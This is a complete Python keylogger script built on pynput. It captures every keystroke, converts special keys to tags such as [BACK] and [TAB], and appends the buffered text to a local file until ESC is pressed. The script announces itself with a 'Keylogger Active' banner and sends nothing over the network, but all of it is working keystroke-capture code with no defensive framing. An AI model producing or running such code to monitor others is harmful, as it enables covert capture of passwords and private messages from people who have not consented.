from pynput.keyboard import Key, Listener
import logging

# Set up logging configuration for cleaner file handling
log_file = "key_log.txt"
logging.basicConfig(filename=log_file, level=logging.DEBUG, format='%(asctime)s: %(message)s')

buffer = []
BUFFER_LIMIT = 10  # Write to file every 10 keys to save resources

def save_to_file(data):
    with open(log_file, "a") as f:
        f.write(data)

def on_press(key):
    global buffer
    k = str(key).replace("'", "")

    # Mapping special keys to readable format
    key_map = {
        'Key.space': ' ',
        'Key.enter': '\n',
        'Key.backspace': ' [BACK] ',
        'Key.tab': ' [TAB] ',
        'Key.shift': '', # Ignore shift specifically to keep text clean
    }

    processed_key = key_map.get(k, k if 'Key' not in k else f' [{k}] ')
    buffer.append(processed_key)

    # Flush buffer to file
    if len(buffer) >= BUFFER_LIMIT:
        save_to_file("".join(buffer))
        buffer = []

def on_release(key):
    if key == Key.esc:
        if buffer: # Save remaining keys before exiting
            save_to_file("".join(buffer))
        print(f"\nStopped. Logs saved to {log_file}")
        return False

print(f"{'='*30}\nKeylogger Active (Buffered)\nPress ESC to stop\n{'='*30}")

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
